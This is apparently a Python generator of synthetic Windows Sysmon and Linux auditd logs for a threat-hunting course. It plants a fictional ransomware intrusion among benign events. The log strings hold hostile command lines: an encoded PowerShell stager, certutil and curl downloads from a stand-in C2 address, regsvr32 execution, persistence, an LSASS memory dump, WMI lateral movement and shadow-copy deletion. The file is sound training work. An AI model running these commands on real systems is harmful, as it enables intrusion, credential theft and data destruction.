#!/usr/bin/env python3
"""gen_telemetry.py - build the synthetic endpoint telemetry for TH-200 Module 05.

Deterministic (seeded) generator for two small sample logs that the learner hunts:

  ../data/sysmon.ndjson   Windows endpoint events, EVTX-exported-to-JSON style.
                          Sysmon EIDs 1 (process create), 3 (network connect),
                          10 (process access), 11 (file create), 13 (registry).
  ../data/auditd.ndjson   Linux execve events, normalized from `ausearch -i -m execve`
                          (one JSON object per process execution).

A single intrusion's endpoint footprint is injected into a baseline of benign
activity. Re-running this script reproduces byte-identical files.

This is ORIGINAL synthetic data. IPs are from the RFC 5737 documentation ranges,
hostnames and users are fictional. Nothing here is OffSec material or real logs.

Usage:
  python3 -I gen_telemetry.py          # writes ../data/sysmon.ndjson and auditd.ndjson
  python3 -I gen_telemetry.py --stdout # print both to stdout instead (for diffing)

Tested with CPython 3.12 (standard library only).
"""
import argparse
import json
import os
import random
from datetime import datetime, timedelta

HERE = os.path.dirname(os.path.abspath(__file__))
DATA = os.path.normpath(os.path.join(HERE, "..", "data"))
DAY = "2026-11-18"
BASE = datetime(2026, 11, 18, 8, 0, 0)
C2_IP = "198.51.100.77"  # attacker infrastructure (same host seen on BOTH platforms)

win_events = []   # list of (epoch_seconds, record_dict)
lin_events = []


def wt(offset_s):
    return (BASE + timedelta(seconds=offset_s)).strftime("%Y-%m-%d %H:%M:%S.") + \
        f"{int((offset_s % 1) * 1000):03d}"


def lt(offset_s):
    return (BASE + timedelta(seconds=offset_s)).strftime("%Y-%m-%d %H:%M:%S")


def win(offset, **kw):
    rec = {"UtcTime": wt(offset)}
    rec.update(kw)
    win_events.append((offset, rec))


def lin(offset, **kw):
    rec = {"ts": lt(offset)}
    rec.update(kw)
    lin_events.append((offset, rec))


def proc(offset, host, user, pid, image, cmdline, ppid, pimage):
    win(offset, EventID=1, Computer=host, User=user, ProcessId=pid, Image=image,
        CommandLine=cmdline, ParentProcessId=ppid, ParentImage=pimage)


def execve(offset, host, uid, pid, ppid, exe, comm, pexe, pcomm, cmdline, success="yes"):
    lin(offset, host=host, uid=uid, pid=pid, ppid=ppid, exe=exe, comm=comm,
        pexe=pexe, pcomm=pcomm, cmdline=cmdline, success=success)


# --------------------------------------------------------------------------
# BENIGN WINDOWS BASELINE
# --------------------------------------------------------------------------
def benign_windows():
    rng = random.Random(1337)
    seats = [("FIN-WS-04", "CORP\\mbrown"), ("FIN-WS-07", "CORP\\alee"),
             ("FIN-WS-12", "CORP\\jdoe"), ("HR-WS-02", "CORP\\ksingh")]
    apps = [
        ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "OUTLOOK.EXE"),
        ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe"),
        ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "EXCEL.EXE"),
        ("C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "WINWORD.EXE"),
        ("C:\\Users\\Public\\Teams\\current\\Teams.exe", "Teams.exe"),
        ("C:\\Program Files\\Microsoft VS Code\\Code.exe", "Code.exe"),
        ("C:\\Windows\\System32\\notepad.exe", "notepad.exe"),
    ]
    pid = 4000
    for host, user in seats:
        login = rng.randint(60, 2400)
        # userinit -> explorer
        proc(login, host, user, pid, "C:\\Windows\\explorer.exe",
             "C:\\Windows\\Explorer.EXE", 900, "C:\\Windows\\System32\\userinit.exe")
        exp = pid
        pid += 1
        # benign domain logon script: powershell is COMMON and benign
        proc(login + 3, host, user, pid, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
             "powershell.exe -ExecutionPolicy Bypass -File \\\\DC01\\NETLOGON\\Logon.ps1",
             980, "C:\\Windows\\System32\\gpscript.exe")
        pid += 1
        # a handful of ordinary app launches from explorer
        for _ in range(rng.randint(4, 6)):
            img, name = rng.choice(apps)
            off = login + rng.randint(30, 28000)
            proc(off, host, user, pid, img, f"\"{img}\"", exp, "C:\\Windows\\explorer.exe")
            pid += 1
            # some apps make an outbound https connection
            if name in ("OUTLOOK.EXE", "chrome.exe", "Teams.exe") and rng.random() < 0.7:
                dest = rng.choice(["203.0.113.20", "203.0.113.45", "203.0.113.60"])
                win(off + 2, EventID=3, Computer=host, User=user, Image=img,
                    DestinationIp=dest, DestinationPort=443, Protocol="tcp")
    # system service noise (services.exe -> svchost.exe) on servers + a client
    for host in ["DC01", "FIN-FS-01", "FIN-WS-07"]:
        for _ in range(rng.randint(3, 5)):
            off = rng.randint(0, 30000)
            proc(off, host, "NT AUTHORITY\\SYSTEM", pid, "C:\\Windows\\System32\\svchost.exe",
                 "C:\\Windows\\System32\\svchost.exe -k netsvcs -p", 712,
                 "C:\\Windows\\System32\\services.exe")
            pid += 1
    # legitimate GoogleUpdate scheduled task firing (benign periodic task)
    for off in (5400, 19800, 34200):
        proc(off, "FIN-WS-07", "NT AUTHORITY\\SYSTEM", pid,
             "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe",
             "\"C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe\" /ua /installsource scheduler",
             712, "C:\\Windows\\System32\\svchost.exe")
        pid += 1
    # benign admin on FIN-FS-01: scheduled backup job + a schtasks /query
    proc(1500, "FIN-FS-01", "CORP\\svc_backup", pid, "C:\\Program Files\\Veeam\\Backup\\veeamagent.exe",
         "\"C:\\Program Files\\Veeam\\Backup\\veeamagent.exe\" --job nightly", 712,
         "C:\\Windows\\System32\\taskeng.exe")
    pid += 1
    proc(1800, "FIN-FS-01", "CORP\\admin_dsmith", pid, "C:\\Windows\\System32\\schtasks.exe",
         "schtasks /query /fo LIST", 6200, "C:\\Windows\\System32\\cmd.exe")
    pid += 1
    # benign LOLBin: admin hashing a file with certutil (rare but legitimate)
    proc(2100, "FIN-WS-12", "CORP\\jdoe", pid, "C:\\Windows\\System32\\certutil.exe",
         "certutil -hashfile C:\\Users\\jdoe\\Downloads\\setup.exe SHA256", 6400,
         "C:\\Windows\\System32\\cmd.exe")
    pid += 1
    # benign rundll32 (normal shell invocation) - so rundll32 alone is not a signal
    proc(2400, "HR-WS-02", "CORP\\ksingh", pid, "C:\\Windows\\System32\\rundll32.exe",
         "\"C:\\Windows\\System32\\rundll32.exe\" shell32.dll,Control_RunDLL desk.cpl", 6600,
         "C:\\Windows\\explorer.exe")
    pid += 1


# --------------------------------------------------------------------------
# BENIGN LINUX BASELINE
# --------------------------------------------------------------------------
def benign_linux():
    rng = random.Random(7331)
    # interactive admin over SSH (bash -> common tools)
    tools = [("/usr/bin/ls", "ls", "ls -la"), ("/usr/bin/cat", "cat", "cat config.yml"),
             ("/usr/bin/vim", "vim", "vim app.py"), ("/usr/bin/git", "git", "git pull"),
             ("/usr/bin/docker", "docker", "docker ps"), ("/usr/bin/grep", "grep", "grep -r TODO .")]
    pid = 2000
    for host, uid in [("WEB-APP-01", "1000(ubuntu)"), ("BUILD-01", "1000(deploy)"),
                      ("DB-01", "1000(ubuntu)")]:
        execve(rng.randint(60, 1200), host, uid, pid, 1100, "/usr/bin/bash", "bash",
               "/usr/sbin/sshd", "sshd", "-bash")
        bashpid = pid
        pid += 1
        for _ in range(rng.randint(4, 6)):
            exe, comm, cl = rng.choice(tools)
            execve(rng.randint(0, 30000), host, uid, pid, bashpid, exe, comm,
                   "/usr/bin/bash", "bash", cl)
            pid += 1
    # root cron jobs: CRON -> sh -> backup.sh  (sh spawned by cron is NORMAL)
    for off in (3600, 18000, 32400):
        execve(off, "DB-01", "0(root)", pid, 800, "/bin/dash", "sh", "/usr/sbin/cron",
               "cron", "/bin/sh -c /usr/local/bin/pg_backup.sh")
        shp = pid
        pid += 1
        execve(off + 1, "DB-01", "0(root)", pid, shp, "/usr/local/bin/pg_backup.sh",
               "pg_backup.sh", "/bin/dash", "sh", "/usr/local/bin/pg_backup.sh")
        pid += 1
    # package management + logrotate noise
    execve(4200, "BUILD-01", "0(root)", pid, 801, "/usr/bin/dpkg", "dpkg", "/usr/bin/apt-get",
           "apt-get", "/usr/bin/dpkg --configure -a")
    pid += 1
    execve(5000, "WEB-APP-01", "0(root)", pid, 802, "/usr/sbin/logrotate", "logrotate",
           "/usr/sbin/cron", "cron", "/usr/sbin/logrotate /etc/logrotate.conf")
    pid += 1
    # node_exporter monitoring agent (long-running, benign)
    execve(600, "WEB-APP-01", "999(prometheus)", pid, 803, "/usr/local/bin/node_exporter",
           "node_exporter", "/lib/systemd/systemd", "systemd", "/usr/local/bin/node_exporter")
    pid += 1


# --------------------------------------------------------------------------
# THE INTRUSION  (CRIMSON TARPON ransomware affiliate, cross-platform)
# --------------------------------------------------------------------------
def intrusion():
    H = "FIN-WS-04"
    U = "CORP\\mbrown"
    OUT = "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"
    WW = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
    PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    CMD = "C:\\Windows\\System32\\cmd.exe"
    s = lambda h, m, sec: (h - 8) * 3600 + m * 60 + sec  # offset from 08:00

    # --- Windows: initial access via maldoc -> PowerShell stager ---
    proc(s(9, 14, 2), H, U, 7101, WW, f"\"{WW}\" /n C:\\Users\\mbrown\\Downloads\\Invoice_Nov_2026.doc",
         5310, OUT)  # Outlook -> Word: plausible, benign-looking
    enc = "JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtAA" \
          "CJHZXQtV2ViUmVxdWVzdCBodHRwOi8vMTk4LjUxLjEwMC43Ny9hIHwgSUVY"
    proc(s(9, 14, 48), H, U, 7102, PS,
         f"powershell.exe -nop -w hidden -ep bypass -enc {enc}", 7101, WW)  # Word -> PS : ANOMALY
    win(s(9, 14, 50), EventID=3, Computer=H, User=U, Image=PS,
        DestinationIp=C2_IP, DestinationPort=443, Protocol="tcp")  # C2 download
    # --- Download + execute second stage via LOLBins ---
    proc(s(9, 15, 10), H, U, 7103, "C:\\Windows\\System32\\certutil.exe",
         f"certutil.exe -urlcache -split -f http://{C2_IP}/s.dll C:\\Users\\Public\\s.dll",
         7102, PS)  # certutil download
    win(s(9, 15, 11), EventID=11, Computer=H, User=U, Image="C:\\Windows\\System32\\certutil.exe",
        TargetFilename="C:\\Users\\Public\\s.dll")
    proc(s(9, 15, 30), H, U, 7104, "C:\\Windows\\System32\\regsvr32.exe",
         "regsvr32.exe /s /n /u /i:C:\\Users\\Public\\s.dll scrobj.dll", 7102, PS)  # T1218.010
    # --- Persistence: scheduled task + Run key ---
    proc(s(9, 16, 0), H, U, 7105, "C:\\Windows\\System32\\schtasks.exe",
         "schtasks /create /sc minute /mo 30 /tn \"MicrosoftEdgeUpdateTaskMachineUX\" "
         "/tr \"regsvr32 /s /n /u /i:C:\\Users\\Public\\s.dll scrobj.dll\" /f", 7102, PS)
    proc(s(9, 16, 4), H, U, 7106, "C:\\Windows\\System32\\reg.exe",
         "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v OneDriveSync "
         "/d \"regsvr32 /s /n /u /i:C:\\Users\\Public\\s.dll scrobj.dll\" /f", 7102, PS)
    win(s(9, 16, 5), EventID=13, Computer=H, User=U, Image="C:\\Windows\\System32\\reg.exe",
        TargetObject="HKU\\S-1-5-21-1004\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync",
        Details="regsvr32 /s /n /u /i:C:\\Users\\Public\\s.dll scrobj.dll")
    # --- Discovery ---
    for off, img, cl in [
        (s(9, 17, 0), "C:\\Windows\\System32\\whoami.exe", "whoami /all"),
        (s(9, 17, 20), "C:\\Windows\\System32\\net.exe", "net group \"Domain Admins\" /domain"),
        (s(9, 17, 40), "C:\\Windows\\System32\\nltest.exe", "nltest /dclist:corp"),
    ]:
        proc(off, H, U, 7110, img, cl, 7102, PS)
    # --- Credential access: LSASS dump via comsvcs.dll ---
    proc(s(9, 19, 0), H, U, 7120, "C:\\Windows\\System32\\rundll32.exe",
         "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 "
         "C:\\Users\\Public\\d.bin full", 7102, PS)
    win(s(9, 19, 1), EventID=10, Computer=H, User=U,
        SourceImage="C:\\Windows\\System32\\rundll32.exe",
        TargetImage="C:\\Windows\\System32\\lsass.exe", GrantedAccess="0x1410")
    # --- Lateral movement to the file server via WMI ---
    proc(s(9, 24, 0), H, U, 7130, "C:\\Windows\\System32\\wbem\\WMIC.exe",
         "wmic /node:FIN-FS-01 /user:CORP\\svc_backup process call create "
         "\"regsvr32 /s /n /u /i:C:\\Users\\Public\\s.dll scrobj.dll\"", 7102, PS)
    proc(s(9, 24, 40), "FIN-FS-01", "CORP\\svc_backup", 8140, "C:\\Windows\\System32\\regsvr32.exe",
         "regsvr32 /s /n /u /i:C:\\Users\\Public\\s.dll scrobj.dll", 712,
         "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe")  # parent WmiPrvSE: remote-exec tell
    # --- Impact prep on the file server: delete shadow copies ---
    proc(s(9, 30, 0), "FIN-FS-01", "CORP\\svc_backup", 8150, "C:\\Windows\\System32\\vssadmin.exe",
         "vssadmin delete shadows /all /quiet", 8140, "C:\\Windows\\System32\\regsvr32.exe")

    # --- Linux: same actor pivots to the public web app (same C2 IP) ---
    WH = "WEB-APP-01"
    WWW = "33(www-data)"
    NGINX = "/usr/sbin/nginx"
    SH = "/bin/dash"
    execve(s(9, 20, 11), WH, WWW, 9101, 1200, SH, "sh", NGINX, "nginx",
           "sh -c id;uname -a")  # web shell: nginx -> sh : ANOMALY
    execve(s(9, 20, 12), WH, WWW, 9102, 9101, "/usr/bin/id", "id", SH, "sh", "id")
    execve(s(9, 20, 13), WH, WWW, 9103, 9101, "/usr/bin/uname", "uname", SH, "sh", "uname -a")
    execve(s(9, 20, 20), WH, WWW, 9104, 9101, "/usr/bin/cat", "cat", SH, "sh", "cat /etc/passwd")
    execve(s(9, 20, 40), WH, WWW, 9105, 9101, "/usr/bin/curl", "curl", SH, "sh",
           f"curl -s -o /tmp/.sysd http://{C2_IP}/l")  # SAME C2 IP as Windows
    execve(s(9, 20, 45), WH, WWW, 9106, 9101, "/usr/bin/chmod", "chmod", SH, "sh",
           "chmod +x /tmp/.sysd")
    execve(s(9, 20, 50), WH, WWW, 9107, 9101, "/tmp/.sysd", ".sysd", SH, "sh", "/tmp/.sysd")
    # persistence via cron, and SUID discovery
    execve(s(9, 21, 10), WH, WWW, 9108, 9101, "/usr/bin/crontab", "crontab", SH, "sh",
           "crontab -")  # installs */10 beacon job
    execve(s(9, 21, 30), WH, WWW, 9109, 9101, "/usr/bin/find", "find", SH, "sh",
           "find / -perm -4000 -type f")  # SUID hunt for priv-esc


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--stdout", action="store_true")
    args = ap.parse_args()

    benign_windows()
    benign_linux()
    intrusion()

    win_events.sort(key=lambda t: t[0])
    lin_events.sort(key=lambda t: t[0])
    win_lines = [json.dumps(r) for _, r in win_events]
    lin_lines = [json.dumps(r) for _, r in lin_events]

    if args.stdout:
        print("# sysmon.ndjson\n" + "\n".join(win_lines))
        print("\n# auditd.ndjson\n" + "\n".join(lin_lines))
        return
    os.makedirs(DATA, exist_ok=True)
    with open(os.path.join(DATA, "sysmon.ndjson"), "w") as f:
        f.write("\n".join(win_lines) + "\n")
    with open(os.path.join(DATA, "auditd.ndjson"), "w") as f:
        f.write("\n".join(lin_lines) + "\n")
    print(f"wrote {len(win_lines)} Windows + {len(lin_lines)} Linux events to {DATA}")


if __name__ == "__main__":
    main()
